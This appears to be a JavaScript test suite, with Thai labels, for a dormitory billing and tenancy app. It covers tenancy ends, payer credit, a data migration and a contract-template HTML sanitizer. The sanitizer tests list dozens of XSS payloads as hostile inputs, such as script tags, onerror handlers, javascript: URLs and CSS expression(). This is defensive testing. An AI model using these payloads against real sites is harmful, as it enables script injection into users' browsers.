  const inv = (id, room, month, tenant, total, tenancyId) => insertRow_(SHEETS.BILL_INVOICES, { id, month, room, tenant, tenancyId: tenancyId || '', status: 'ออกแล้ว', docNo: 'INV' + month.replace('-', '') + String(++seq).padStart(6, '0'), issueDate: month + '-01', dueDate: month + '-10', lines: '[]', extras: '[]', note: '', subtotal: total, roundAdjust: 0, total, issuedBy: 'a', issuedAt: month + '-01T00:00:00.000Z', history: '[]', updatedAt: month + '-01T00:00:00.000Z' });
  const outRow = room => as('billPay.outstanding').data.rooms.filter(r => r.room === room)[0];
  const save = rec => as('tenancy.save', { record: rec });

  // ---- 1) ห้องว่างหลังจบการเข้าพัก: ผู้จ่ายตั้งต้น = การเข้าพักที่จบล่าสุด · เครดิตเก่าไม่ไปถึงผู้เช่าใหม่ ----
  const A = save({ room: '311', tenant: { name: 'ผู้เช่า เอ ทดสอบ' }, moveInDate: '2026-01-01', contractStart: '2026-01-01', contractMonths: 12 }).data.tenancy;
  inv('BI-FX01', '311', '2026-10', 'ผู้เช่า เอ ทดสอบ', 300000, A.id);
  const invSnap = () => JSON.stringify(readRows_(SHEETS.BILL_INVOICES));
  const iBefore = invSnap();
  check('จบการเข้าพัก (311) สำเร็จ · ห้องว่าง · บิลที่ออกแล้วไม่ถูกลบ/แก้', [as('tenancy.end', { id: A.id, moveOutDate: '2026-10-31' }).ok, readRows_(SHEETS.ROOMS).filter(r => r.room === '311')[0].status, invSnap() === iBefore], [true, 'ว่าง', true]);
  const v1 = outRow('311');
  check('ห้องว่างหลังจบ: ยอดค้างของผู้เช่าที่จบยังเห็น · ผู้จ่ายตั้งต้น = การเข้าพักที่จบล่าสุด', [v1.outstanding, v1.tenancyId === A.id, (v1.payerChoices || [])[0] && v1.payerChoices[0].tenancyId === A.id], [300000, true, true]);
  const pv = as('billPay.record', { room: '311', payDate: '2026-11-05', amount: 400000, channel: 'เงินสด', confirm: true });
  check('จ่ายเกินที่ห้องว่าง: ใบเสร็จ+เครดิตเป็นของผู้เช่าที่จบ (ผูก tenancyId ไม่ใช่ชื่อว่าง)', [pv.ok, pv.data.payment.payerTenancyId === A.id, pv.data.payment.payer, pv.data.payment.creditAdded], [true, true, 'ผู้เช่า เอ ทดสอบ', 100000]);
  const B = save({ room: '311', tenant: { name: 'ผู้เช่า บี ทดสอบ' }, moveInDate: '2026-11-10' }).data.tenancy;
  const v2 = outRow('311');
  check('ผู้เช่าใหม่ (311) ไม่ได้เครดิต/หนี้ของผู้เช่าเดิม · เครดิตเดิมยังเป็นของเดิม', [v2.outstanding, v2.credit, v2.otherCredit, v2.tenancyId === B.id], [0, 0, 100000, true]);
  // ห้องที่ไม่เคยมีการเข้าพักเลย (ข้อมูลเดิม): ชื่อว่าง = จับคู่ทุกคน ยังทำงานแบบเดิม
  inv('BI-FX02', '312', '2026-10', 'ผู้เช่าเดิมไม่มีทะเบียน', 90000);
  check('ห้องที่ไม่มีการเข้าพักเลย: ผู้เช่าว่าง = เห็นบิลค้างทั้งห้องแบบเดิม', [outRow('312').outstanding, outRow('312').tenancyId || ''], [90000, '']);

  // ---- 3) การเข้าพัก Horga ที่จบแต่ไม่มีวันย้ายออก ไม่บล็อกคนใหม่ที่เข้าก่อนวันสิ้นสุดสัญญาเดิม (เตือนแทน) ----
  const th = insertRow_(SHEETS.TENANTS, { id: 'TN-FX-H', source: 'horga', name: 'ผู้เช่า ฮอร์กา เก่า' });
  insertRow_(SHEETS.TENANCIES, { id: 'TC-FX-H', room: '314', tenantId: th.id, coTenantIds: '[]', status: 'ended', moveInDate: '2026-01-01', contractStart: '2026-01-01', contractMonths: 12, contractEnd: '2026-12-31', moveOutDate: '', terms: '[]', source: 'horga', history: '[]' });
  const ov = save({ room: '314', tenant: { name: 'ผู้เช่า เข้าก่อนสิ้นสัญญา' }, moveInDate: '2026-06-01' });
  check('เข้าพักใหม่ซ้อนช่วงสัญญาเดิมที่จบแล้วแต่ไม่มีวันย้ายออก: ไม่บล็อก แต่มีคำเตือน', [ov.ok, ov.ok && ov.data.warnings.length >= 1], [true, true]);

  // ---- 4) ห้อง "ปิดปรับปรุง" ไม่ถูกทับเป็น "มีผู้เช่า" ----
  setRoom('315', { status: 'ปิดปรับปรุง' });
  const cl = save({ room: '315', tenant: { name: 'ผู้เช่า ห้องปิดปรับปรุง' }, moveInDate: '2026-12-01' });
  const r315 = readRows_(SHEETS.ROOMS).filter(r => r.room === '315')[0];
  check('ห้องปิดปรับปรุง + บันทึกผู้เข้าพัก: สถานะคงเป็นปิดปรับปรุง · ชื่อ/วันเข้าอยู่ตามทะเบียนผู้เช่า', [cl.ok, r315.status, r315.tenant, r315.moveIn], [true, 'ปิดปรับปรุง', 'ผู้เช่า ห้องปิดปรับปรุง', '2026-12-01']);

  // ---- 5) ผู้เช่า (คน) ไม่กำพร้าเมื่อบันทึกไม่สำเร็จ · ลบการเข้าพักที่จบแล้วไม่แตะห้อง ----
  const tCount = readRows_(SHEETS.TENANTS).length;
  check('บันทึกผู้เข้าพักไม่สำเร็จ (วันที่ผิด) ไม่ทิ้งแถวผู้เช่ากำพร้า', [save({ room: '316', tenant: { name: 'ไม่ควรถูกสร้าง' }, moveInDate: '2026-13-45' }).ok, readRows_(SHEETS.TENANTS).length], [false, tCount]);
  setRoom('316', { status: 'มีผู้เช่า', tenant: 'ชื่อเดิมในผังห้อง', phone: '' });
  const te = insertRow_(SHEETS.TENANTS, { id: 'TN-FX-E', source: 'manual', name: 'ผู้เช่า จบแล้ว ไม่มีบิล' });
  insertRow_(SHEETS.TENANCIES, { id: 'TC-FX-E', room: '316', tenantId: te.id, coTenantIds: '[]', status: 'ended', moveInDate: '2025-01-01', moveOutDate: '2025-06-30', terms: '[]', source: 'manual', history: '[]' });
  check('ลบการเข้าพักที่จบแล้ว: ไม่ sync ห้อง (ผังห้องที่ยังมีชื่อเดิมไม่ถูกล้าง)', [as('tenancy.remove', { id: 'TC-FX-E', reason: 'ลบรายการทดสอบ' }).ok, readRows_(SHEETS.ROOMS).filter(r => r.room === '316')[0].tenant, readRows_(SHEETS.ROOMS).filter(r => r.room === '316')[0].status], [true, 'ชื่อเดิมในผังห้อง', 'มีผู้เช่า']);

  // ---- 5) ย้ายข้อมูล: ช่อง department/yearPosition · ไม่สร้างซ้ำหลังลบ · ยอดทุกฝ่าย ----
  [SHEETS.BILL_INVOICES, SHEETS.BILL_PAYMENTS, SHEETS.TENANTS, SHEETS.TENANCIES].forEach(clearSheet_);
  readRows_(SHEETS.ROOMS).forEach(r => updateRow_(SHEETS.ROOMS, r._row, Object.assign({}, r, { status: 'ว่าง', tenant: '', phone: '', moveIn: '' })));
  insertRow_(SHEETS.HORGA_TENANTS, { id: '211|2025-05-01', room: '211', startDate: '2025-05-01', endDate: '2026-04-30', contractMonths: 12, name: 'ผู้เช่า ภาควิชา ทดสอบ', department: 'ภาควิชา ทดสอบ', yearPosition: 'ปี 3', moveOutDate: '2026-04-30', tenancyStatus: 'ย้ายออก', inCurrentList: false });
  inv('BI-FX03', '211', '2026-03', 'ผู้เช่า ภาควิชา ทดสอบ', 250000);
  const pv2 = as('tenancy.migratePreview').data;
  const bal = pv2.balances.filter(b => b.room === '211')[0] || {};
  check('ตรวจยอดก่อน-หลัง: มียอดรวมทุกฝ่ายของห้อง (all) ทั้งก่อนและหลัง เป็นตัวเลข และเท่ากัน', [!!bal.all, bal.all && typeof bal.all.before.outstanding, bal.all && JSON.stringify(bal.all.before) === JSON.stringify(bal.all.after), pv2.balanced], [true, 'number', true, true]);
  const ap1 = as('tenancy.migrateApply', { previewKey: as('tenancy.migratePreview').data.previewKey });
  const tr = readRows_(SHEETS.TENANTS)[0] || {};
  check('ย้ายข้อมูล: ช่องภาควิชา/ชั้นปี-ตำแหน่ง ติดไปด้วย', [ap1.ok, tr.department, tr.yearPosition], [true, 'ภาควิชา ทดสอบ', 'ปี 3']);
  check('ภาควิชา/ชั้นปี ถูกตัดจากไฟล์สำรอง Drive · ผู้ที่ไม่ใช่ผู้ดูแลไม่เห็น', [billBackupDump_().sheets[SHEETS.TENANTS].some(r => 'department' in r || 'yearPosition' in r), JSON.stringify(api('tenant.get', { _session: api('auth.login', { username: 'invedit', password: 'TestPass#2026' }).data.session, id: tr.id })).indexOf('ภาควิชา ทดสอบ') >= 0], [false, false]);
  const tcRow = readRows_(SHEETS.TENANCIES)[0];
  check('ลบการเข้าพักที่ย้ายมา (ไม่มีบิลผูก... บิลผูกอยู่ จึงลบไม่ได้)', as('tenancy.remove', { id: tcRow.id, reason: 'ทดสอบลบ' }).ok, false);
  readRows_(SHEETS.BILL_INVOICES).forEach(r => updateRow_(SHEETS.BILL_INVOICES, r._row, Object.assign({}, r, { tenancyId: '' })));
  check('ลบการเข้าพักที่ไม่มีบิลผูกแล้ว → ย้ายข้อมูลซ้ำไม่สร้างกลับมา (ไม่ซ้ำ ทั้งผู้เช่า/การเข้าพัก)', [as('tenancy.remove', { id: tcRow.id, reason: 'ทดสอบลบ' }).ok, (r => [r.created.tenants, r.created.tenancies])(as('tenancy.migrateApply', { previewKey: as('tenancy.migratePreview').data.previewKey }).data), readRows_(SHEETS.TENANCIES).length, readRows_(SHEETS.TENANTS).length], [true, [0, 0], 0, 1]);
  clearSheet_(SHEETS.TENANTS);
  check('แม้ล้างแถวผู้เช่า การเข้าพักที่ลบแล้วยังไม่ถูกสร้างใหม่ (จำรหัส Horga ที่ลบไว้)', (r => [r.created.tenants, r.created.tenancies])(as('tenancy.migrateApply', { previewKey: as('tenancy.migratePreview').data.previewKey }).data), [0, 0]);
  [SHEETS.HORGA_TENANTS, SHEETS.BILL_INVOICES, SHEETS.TENANTS, SHEETS.TENANCIES].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_REMOVED_HORGA');
}
onCloudflare_ = _cfHost;


console.log('\n── 2a-r3. รอบแก้ผลตรวจภาพรวม: บิลชื่อไม่ตรงไม่ผูกตามช่วงวัน · รวมกับของเดิม · วันย้ายออก · ใบเสร็จไม่มีชื่อ · คีย์ตัวอย่าง ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const edS = api('auth.login', { username: 'invedit', password: 'TestPass#2026' }).data.session;
  const ed = (action, p) => api(action, Object.assign({ _session: edS }, p || {}));
  [SHEETS.BILL_INVOICES, SHEETS.BILL_PAYMENTS, SHEETS.HORGA_TENANTS, SHEETS.TENANTS, SHEETS.TENANCIES].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_REMOVED_HORGA');
  const setRoom = (room, o) => { const r = readRows_(SHEETS.ROOMS).filter(x => x.room === room)[0]; updateRow_(SHEETS.ROOMS, r._row, Object.assign({}, r, o)); };
  readRows_(SHEETS.ROOMS).forEach(r => updateRow_(SHEETS.ROOMS, r._row, Object.assign({}, r, { status: 'ว่าง', tenant: '', phone: '', moveIn: '' })));
  ['411', '412', '414', '415', '416'].forEach(r => as('billRoom.save', { rooms: [r], patch: { rentRoom: 3000, rentFurniture: 0, elecMethod: 'ไม่เก็บ', waterMethod: 'ไม่เก็บ' } }));
  let seq = 9500;
  const inv = (id, room, month, tenant, total) => insertRow_(SHEETS.BILL_INVOICES, { id, month, room, tenant, tenancyId: '', status: 'ออกแล้ว', docNo: 'INV' + month.replace('-', '') + String(++seq).padStart(6, '0'), issueDate: month + '-01', dueDate: month + '-10', lines: '[]', extras: '[]', note: '', subtotal: total, roundAdjust: 0, total, issuedBy: 'a', issuedAt: month + '-01T00:00:00.000Z', history: '[]', updatedAt: month + '-01T00:00:00.000Z' });
  const hor = (room, start, o) => insertRow_(SHEETS.HORGA_TENANTS, Object.assign({ id: room + '|' + start, room, startDate: start, endDate: '', contractMonths: 12, name: '', nickname: '', phone: '', idCard: '', address: '', email: '', lineId: '', emergencyName: '', depositSatang: null, depositDocNo: '', moveOutDate: '', tenancyStatus: 'เช่าอยู่', inCurrentList: false }, o));
  const outRow = room => as('billPay.outstanding').data.rooms.filter(r => r.room === room)[0];
  const tcs = room => readRows_(SHEETS.TENANCIES).filter(t => t.room === room);

  // ---- 1) บิลมีชื่อแต่ไม่ตรงชื่อไหนในห้อง: ไม่ผูกตามช่วงวัน (ค้างไว้ในรายงาน) · ยอดผู้เช่าใหม่ไม่รวม ----
  setRoom('411', { status: 'มีผู้เช่า', tenant: 'ผู้เช่า ใหม่ ซี', moveIn: '2026-12-01' });
  inv('BI-R301', '411', '2026-12', 'ผู้เช่า เก่า ซี', 300000);
  // ---- 2) ของที่บันทึกเองก่อนย้ายข้อมูล + แถว Horga ชื่อเดียวกัน → รวมเป็นอันเดียว (เติมเฉพาะช่องว่าง) ----
  as('tenancy.save', { record: { room: '412', tenant: { name: 'ผู้เช่า ซ้ำ ดี' }, moveInDate: '2026-02-01' } });
  hor('412', '2026-01-15', { name: 'ผู้เช่า ซ้ำ ดี', endDate: '2027-01-14', contractMonths: 12, depositSatang: 500000, inCurrentList: true });
  // ---- 3) Horga: จบแต่ไม่มีวันย้ายออก → วันก่อนผู้เช่าถัดไปเริ่ม · วันย้ายออกในอนาคต = ยังอยู่ ----
  hor('414', '2025-01-01', { name: 'ผู้เช่า เอ สี่', endDate: '2025-12-31', tenancyStatus: 'ย้ายออก' });
  hor('414', '2025-07-01', { name: 'ผู้เช่า บี สี่', endDate: '2026-06-30', inCurrentList: true });
  hor('416', '2026-01-01', { name: 'ผู้เช่า ซี สี่', endDate: '2026-12-31', inCurrentList: true, moveOutDate: '2099-01-01' });
  // ---- 6) ใบเสร็จเดิมไม่มีชื่อผู้จ่าย → ผูกกับการเข้าพักที่ครอบวันที่รับ ----
  hor('415', '2025-01-01', { name: 'ผู้เช่า อี ห้า', endDate: '2025-12-31', moveOutDate: '2025-12-31', tenancyStatus: 'ย้ายออก' });
  hor('415', '2026-01-01', { name: 'ผู้เช่า เอฟ ห้า', endDate: '2026-12-31', inCurrentList: true });
  insertRow_(SHEETS.BILL_PAYMENTS, { id: 'P-R601', status: 'ยืนยันแล้ว', docNo: 'RC202603000901', room: '415', payer: '', payDate: '2026-03-05', amount: 10000, channel: 'เงินสด', allocations: '[]', creditAdded: 10000, history: '[]', updatedAt: '2026-03-05T00:00:00.000Z' });

  const pv = as('tenancy.migratePreview').data;
  check('ตัวอย่าง: บิลชื่อไม่ตรง (411) ไม่ถูกผูกตามช่วงวัน ขึ้นในรายการผูกไม่ได้ · ยอดก่อน=หลัง', [pv.unlinkedInvoices.map(i => i.id), pv.balanced, pv.diffRooms], [['BI-R301'], true, []]);
  const c412 = (pv.merged || []).map(m => m.room);
  check('ตัวอย่าง: แถว Horga ชื่อซ้ำกับที่บันทึกเอง (412) = รวมกับของเดิม ไม่สร้างใหม่', [c412, (pv.counts.tenancies)], [['412'], 6]);
  check('ตัวอย่าง: วันย้ายออกที่เติมให้ (414) ขึ้นในรายงาน', (pv.moveOutsFilled || []).map(m => [m.room, m.moveOutDate]), [['414', '2025-06-30']]);
  check('ตัวอย่างมีคีย์ยืนยัน (previewKey)', typeof pv.previewKey === 'string' && pv.previewKey.length > 3, true);
  check('ยืนยัน: คีย์ไม่ตรงกับที่ดูตัวอย่าง → ปฏิเสธ · ไม่เขียนอะไร', [as('tenancy.migrateApply', { previewKey: 'ผิด' }).ok, tcs('414').length], [false, 0]);
  const ap = as('tenancy.migrateApply', { previewKey: pv.previewKey });
  check('ยืนยันด้วยคีย์ที่ถูกต้อง สำเร็จ', ap.ok, true);
  check('บิล 411 ยังไม่ผูก · ยอดผู้เช่าใหม่ไม่รวมบิลชื่อเก่า', [readRows_(SHEETS.BILL_INVOICES).filter(i => i.id === 'BI-R301')[0].tenancyId, outRow('411').outstanding], ['', 0]);
  const t412 = tcs('412');
  check('412: การเข้าพักเดียว · วันเข้าพักที่บันทึกเองคงเดิม · เติมช่องว่างจาก Horga (วันทำสัญญา ระยะ เงินประกัน รหัส Horga)', [t412.length, t412[0].moveInDate, t412[0].contractStart, t412[0].contractMonths, t412[0].depositSatang, t412[0].horgaTenantId], [1, '2026-02-01', '2026-01-15', 12, 500000, '412|2026-01-15']);
  const a414 = tcs('414').filter(t => t.horgaTenantId === '414|2025-01-01')[0];
  check('414: ผู้เช่าเก่าที่ไม่มีวันย้ายออก ได้วันก่อนผู้เช่าถัดไปเริ่ม · จบแล้ว', [a414.moveOutDate, a414.status], ['2025-06-30', 'ended']);
  const c416 = tcs('416')[0];
  check('416: Horga ที่วันย้ายออกอยู่ในอนาคต = ยังอยู่ (active) เก็บวันย้ายออกไว้', [c416.status, c416.moveOutDate], ['active', '2099-01-01']);
  check('ย้ายข้อมูลซ้ำ: ไม่สร้าง/รวมซ้ำ', (r => [r.created.tenancies, r.created.tenants, r.merged])(as('tenancy.migrateApply', { previewKey: as('tenancy.migratePreview').data.previewKey }).data), [0, 0, 0]);
  const p601 = readRows_(SHEETS.BILL_PAYMENTS).filter(p => p.id === 'P-R601')[0];
  const f415 = tcs('415').filter(t => t.horgaTenantId === '415|2026-01-01')[0];
  check('ใบเสร็จเดิมไม่มีชื่อผู้จ่าย ผูกกับการเข้าพักที่ครอบวันที่รับ (415)', p601.payerTenancyId, f415.id);

  // ---- 4) จบการเข้าพักล่วงหน้ายังไม่ได้ ----
  const fut = as('tenancy.end', { id: c416.id, moveOutDate: '2099-02-01' });
  check('จบการเข้าพัก: วันที่ย้ายออกเป็นอนาคต → วางแผนล่วงหน้า (ยัง active · เก็บวัน/ธงกำลังจะย้ายออก)', [fut.ok, tcs('416')[0].status, tcs('416')[0].moveOutDate, !!(fut.data && fut.data.tenancy && fut.data.tenancy.movingOut)], [true, 'active', '2099-02-01', true]);

  // ---- 7) เปลี่ยนผู้เช่าหลักของการเข้าพัก: ผู้ดูแลเท่านั้น ----
  const other = readRows_(SHEETS.TENANTS).filter(t => t.id !== t412[0].tenantId)[0].id;
  check('เปลี่ยนผู้เช่าหลักของการเข้าพัก: ผู้แก้ไขทำไม่ได้ ผู้ดูแลทำได้', [ed('tenancy.save', { record: { id: t412[0].id, tenantId: other } }).ok, tcs('412')[0].tenantId === t412[0].tenantId, as('tenancy.save', { record: { id: t412[0].id, tenantId: other } }).ok], [false, true, true]);
  check('บันทึกสัญญาทั่วไป (ไม่เปลี่ยนผู้เช่าหลัก) ผู้แก้ไขยังทำได้', ed('tenancy.save', { record: { id: t412[0].id, depositDocNo: 'RD-TEST' } }).ok, true);

  // ---- 7) ยอดต่างกัน: ต้องส่งคีย์ตัวอย่างที่ตรงกัน จึงยืนยันได้ ----
  [SHEETS.TENANTS, SHEETS.TENANCIES, SHEETS.HORGA_TENANTS, SHEETS.BILL_PAYMENTS].forEach(clearSheet_);
  readRows_(SHEETS.BILL_INVOICES).forEach(r => updateRow_(SHEETS.BILL_INVOICES, r._row, Object.assign({}, r, { tenancyId: '' })));
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
  setRoom('416', { status: 'มีผู้เช่า', tenant: 'ชื่อ ห้อง ไม่ตรง' });
  hor('416', '2026-01-01', { name: 'ชื่อ ฮอร์กา ต่าง', endDate: '2026-12-31', inCurrentList: true });
  inv('BI-R701', '416', '2026-10', 'ชื่อ ห้อง ไม่ตรง', 100000);
  const pv2 = as('tenancy.migratePreview').data;
  check('ยอดต่างกัน (416): ตัวอย่างบอกห้องที่ต่าง', [pv2.balanced, pv2.diffRooms.indexOf('416') >= 0], [false, true]);
  check('ยืนยันทั้งที่ยอดต่าง: ไม่ส่งคีย์ → ปฏิเสธ · ส่งคีย์ผิด → ปฏิเสธ', [as('tenancy.migrateApply', { acceptDifferences: true }).ok, as('tenancy.migrateApply', { acceptDifferences: true, previewKey: 'ผิด' }).ok, readRows_(SHEETS.TENANCIES).length], [false, false, 0]);
  check('ยืนยันทั้งที่ยอดต่าง: ส่งคีย์ตัวอย่างที่ตรง → สำเร็จ', as('tenancy.migrateApply', { acceptDifferences: true, previewKey: pv2.previewKey }).ok, true);
  [SHEETS.HORGA_TENANTS, SHEETS.BILL_INVOICES, SHEETS.TENANTS, SHEETS.TENANCIES].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
}
onCloudflare_ = _cfHost;


console.log('\n── 2b. แม่แบบสัญญา: ตัวกรอง HTML · ช่องข้อมูล · เติมค่า · แม่แบบ/ประวัติ · ข้อความเฉพาะห้อง · สิทธิ์ · ปิดบังข้อมูล · ไฟล์สำรอง ──');
onCloudflare_ = () => true;
{
  const as = (action, p) => api(action, Object.assign({ _key: adminKey }, p || {}));
  const login = u => api('auth.login', { username: u, password: 'TestPass#2026' }).data.session;
  const edS = login('invedit'), vwS = login('rptview');
  const ed = (action, p) => api(action, Object.assign({ _session: edS }, p || {}));
  const vw = (action, p) => api(action, Object.assign({ _session: vwS }, p || {}));
  [SHEETS.BILL_INVOICES, SHEETS.BILL_PAYMENTS, SHEETS.HORGA_TENANTS, SHEETS.TENANTS, SHEETS.TENANCIES, SHEETS.CONTRACT_TEMPLATES].forEach(clearSheet_);
  PropertiesService.getScriptProperties().deleteProperty('TENANCY_MIGRATED_AT');
  const S = contractSanitize_;

  // ---- ตาราง/สิทธิ์ ----
  check('ContractTemplates อยู่ใน BILL_SHEETS · ไม่ซิงก์ · Tenancies มีคอลัมน์ใหม่ต่อท้าย', [BILL_SHEETS.indexOf('ContractTemplates') >= 0, syncable_('ContractTemplates'), SCHEMA.Tenancies.slice(-7, -3).map(c => c.key), SCHEMA.ContractTemplates.map(c => c.key)],
    [true, false, ['templateId', 'contractHtml', 'contractHtmlAt', 'contractHtmlBy'], ['id', 'name', 'html', 'isDefault', 'archived', 'createdAt', 'createdBy', 'updatedAt', 'updatedBy', 'history']]);
  const writes = ['contractTpl.save', 'contractTpl.remove', 'contractTpl.setDefault', 'contract.saveRoomText', 'contract.resetRoomText', 'contract.setTemplate'];
  const reads = ['contractTpl.list', 'contractTpl.get', 'contractTpl.fields', 'contractTpl.preview', 'contract.render'];
  check('คำสั่งเขียนแม่แบบ/สัญญา = WRITE + MUTATING + ADMIN_ONLY ทั้งหมด · คำสั่งอ่านไม่ใช่ WRITE/ADMIN_ONLY', [writes.map(a => WRITE_ACTIONS.test(a) && MUTATING_ACTIONS.test(a) && ADMIN_ONLY_ACTIONS.test(a)).every(Boolean), reads.map(a => WRITE_ACTIONS.test(a) || MUTATING_ACTIONS.test(a) || ADMIN_ONLY_ACTIONS.test(a))], [true, [false, false, false, false, false]]);
  check('คำสั่งแม่แบบ/สัญญามีครบทุกเส้นทาง', writes.concat(reads).filter(a => typeof API_ROUTES[a] !== 'function').length, 0);
  check('ใช้ไม่ได้นอก Cloudflare (requireBillHost_)', (() => { onCloudflare_ = _cfHost; const r = [as('contractTpl.list').ok, as('contractTpl.fields').ok, as('contractTpl.save', { name: 'x', html: '<p>x</p>' }).ok]; onCloudflare_ = () => true; return r; })(), [false, false, false]);

  // ---- ตัวกรอง HTML: ต้องไม่เหลือโค้ดที่รันได้ ----
  const ALLOWED = 'p|br|b|strong|i|em|u|s|h1|h2|h3|h4|ul|ol|li|table|thead|tbody|tr|th|td|span|div|blockquote|hr';
  const tagsOf = o => (o.match(/<[^>]*>/g) || []);
  const wellFormed = o => {
    const rest = o.replace(new RegExp('</(?:' + ALLOWED + ')>', 'g'), '').replace(new RegExp('<(?:' + ALLOWED + ')(?: (?:style|class|colspan|rowspan)="[a-z0-9#%.,():; \\-]*")*>', 'g'), '');
    return rest.indexOf('<') < 0 && rest.indexOf('>') < 0;
  };
  const balanced = o => { let d = 0, ok = true; (o.match(/<\/?(?:p|b|strong|i|em|u|s|h1|h2|h3|h4|ul|ol|li|table|thead|tbody|tr|th|td|span|div|blockquote)(?: [^>]*)?>/g) || []).forEach(t => { d += t.charAt(1) === '/' ? -1 : 1; if (d < 0) ok = false; }); return ok && d === 0; };
  const noExec = o => !/javascript|expression|url\(|!important|@import|\son[a-z]+=|\ssrc=|\shref=|<script|<iframe|<svg|<img|<a[ >]/i.test(tagsOf(o).join(''));
  const hostile = [
    '<script>alert(1)</script>ok', '<SCRIPT >alert(1)</SCRIPT>ok', '<ScRiPt\n>alert(1)</script >ok', '<script/x>alert(1)</script>', '<scr<script>ipt>alert(1)</scr</script>ipt>',
    '<img src=x onerror=alert(1)>t', '<img src="x" onerror="alert(1)"/>t', '<svg/onload=alert(1)>rest', '<svg><script>alert(1)</script></svg>after', '<math><mi xlink:href="javascript:alert(1)">x</mi></math>',
    '<iframe src="javascript:alert(1)"></iframe>z', '<iframe src=x>never closed', '<a href="javascript:alert(1)">link</a>after', '<a href="&#106;avascript:alert(1)">x</a>',
    '<p onclick="alert(1)" onmouseover=alert(2) style="text-align:center">a</p>', '<p/onclick=alert(1)>a</p>', '<p style="background:url(javascript:alert(1))">x</p>',
    '<p style="color:red;background-color:url(x)">x</p>', '<p style="font-size:expression(alert(1))">x</p>', '<p style="color:red !important">x</p>', '<p style="width:expression(alert(1))">x</p>',
    '<p style="color:&#114;ed">x</p>', '<p style="text-align:center;;;;">x</p>', '<p style="behavior:url(x.htc)">x</p>', '<p style="color:r\\65 d">x</p>', '<p style="color:/*x*/red">x</p>',
    '<p style="margin-left:-9999px">x</p>', '<p style="font-size:999999px">x</p>', '<style>p{x:expression(alert(1))}</style>x', '<link rel=stylesheet href=x>x', '<meta http-equiv=refresh content="0;url=x">x',
    '<object data=x></object>x', '<embed src=x>x', '<form action=x><input name=a></form>x', '<button onclick=x()>b</button>c', '<textarea><script>alert(1)</script></textarea>t', '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
    '<!-- <script>alert(1)</script> -->x', '<!--[if IE]><script>alert(1)</script><![endif]-->x', '<![CDATA[<script>alert(1)</script>]]>x', '<?xml version="1.0"?>x', '<!DOCTYPE html>x',
    '&lt;script&gt;alert(1)&lt;/script&gt;', '&#60;script&#62;alert(1)&#60;/script&#62;', '&#x3c;script&#x3e;alert(1)', '&amp;lt;script&amp;gt;', '&lt;img src=x onerror=alert(1)&gt;', '&#0000060;script>alert(1)',
    '<scr\u0000ipt>alert(1)</scr\u0000ipt>x', '<sc​ript>alert(1)</script>x', '<\u0000script>x', '<p\u0000 onclick=alert(1)>x</p>', 'a < b and c > d', '<<script>script>alert(1)//<</script>/script>',
    '<p title="a>b" onclick="alert(1)">x</p>', '<p title=\'a>b\' onclick=\'alert(1)\'>x</p>', '<p\nonclick\n=\nalert(1)\n>x</p>', '<p style="x:y" style="color:red" style=\'text-align:center\'>x</p>',
    '<div><div><div><div><div><div><div><div><div><div>'.repeat(10) + 'deep', '<td colspan="2147483647" rowspan="-1">x</td>', '<td colspan="2 onclick=alert(1)">x</td>', '<p class="ct-sign evil" id="x" name="y">x</p>',
    '<p', '<p style="x', '<p style=x onclick=alert(1)', '</', '<', '<>', '< script>alert(1)</script>', '<p>a</p></p></p></div></table>', '<b><i></b></i>', '<font color="red" onclick=alert(1) size="9" face="x">x</font>',
    '<body onload=alert(1)>x', '<html><head><title>t</title></head><body>b</body></html>', '<base href="//evil/">x', '<video src=x onerror=alert(1)>x</video>', '<audio src=x onerror=alert(1)></audio>x', '<details open ontoggle=alert(1)>x</details>',
    '<table background="javascript:alert(1)"><tr><td>x</td></tr></table>', '<td style="background-image:url(javascript:alert(1))">x</td>', '<x:script xmlns:x="http://www.w3.org/1999/xhtml">alert(1)</x:script>',
    '<p>{ชื่อผู้เช่า}</p><script>x</script>', '<marquee onstart=alert(1)>x</marquee>', '<isindex action=javascript:alert(1)>', '<plaintext>x<script>alert(1)</script>'
  ];
  const bad = hostile.filter(h => { let o; try { o = S(h); } catch (e) { return true; } return !(wellFormed(o) && noExec(o) && balanced(o) && S(o) === o); });
  check('ตัวกรอง: ' + hostile.length + ' รูปแบบโจมตี → ผลลัพธ์รูปแบบถูก (มีแต่แท็ก/แอตทริบิวต์ที่ยอมรับ) ไม่มีโค้ดรันได้ แท็กปิดครบ และกรองซ้ำได้ผลเดิม', bad, []);
  const fx = (inp, exp, label) => check('ตัวกรอง: ' + label, S(inp), exp);
  fx('<script>alert(1)</script>ok', 'ok', 'script ถูกตัดทั้งแท็กและเนื้อหา');
  fx('<ScRiPt >alert(1)</sCrIpT>ok', 'ok', 'script ตัวพิมพ์ผสม');
  fx('<style>p{color:red}</style>x', 'x', 'style ตัดทั้งก้อน');
  fx('<p onclick="alert(1)" style="text-align:center">a</p>', '<p style="text-align:center;">a</p>', 'ตัด on* เก็บ style ที่ยอมรับ');
  fx('<img src=x onerror=alert(1)>t', 't', 'img ถูกตัด');
  fx('<a href="javascript:alert(1)">link</a>after', 'after', 'a ตัดทั้งเนื้อหา');
  fx('<svg><script>alert(1)</script></svg>y', 'y', 'svg ตัดทั้งก้อน');
  fx('<iframe src=x>abc', '', 'iframe ไม่ปิด = ตัดถึงท้าย');
  fx('<!-- <script>alert(1)</script> -->x', 'x', 'ความเห็น HTML ตัดทิ้ง');
  fx('<foo>bar</foo>', 'bar', 'แท็กไม่รู้จัก: ตัดแท็ก เก็บข้อความ');
  fx('<p style="background:url(javascript:alert(1))">x</p>', '<p>x</p>', 'style ที่ไม่อยู่ในรายการ/มี url() ถูกตัด');
  fx('<p style="color:red !important">x</p>', '<p>x</p>', '!important ถูกตัด');
  fx('<p style="font-size:expression(alert(1))">x</p>', '<p>x</p>', 'expression() ถูกตัด');
  fx('<p style="color:&#114;ed;FONT-WEIGHT: Bold">x</p>', '<p style="color:red;font-weight:bold;">x</p>', 'style ถอดรหัส entity แล้วค่อยตรวจ · ตัวพิมพ์เล็ก');
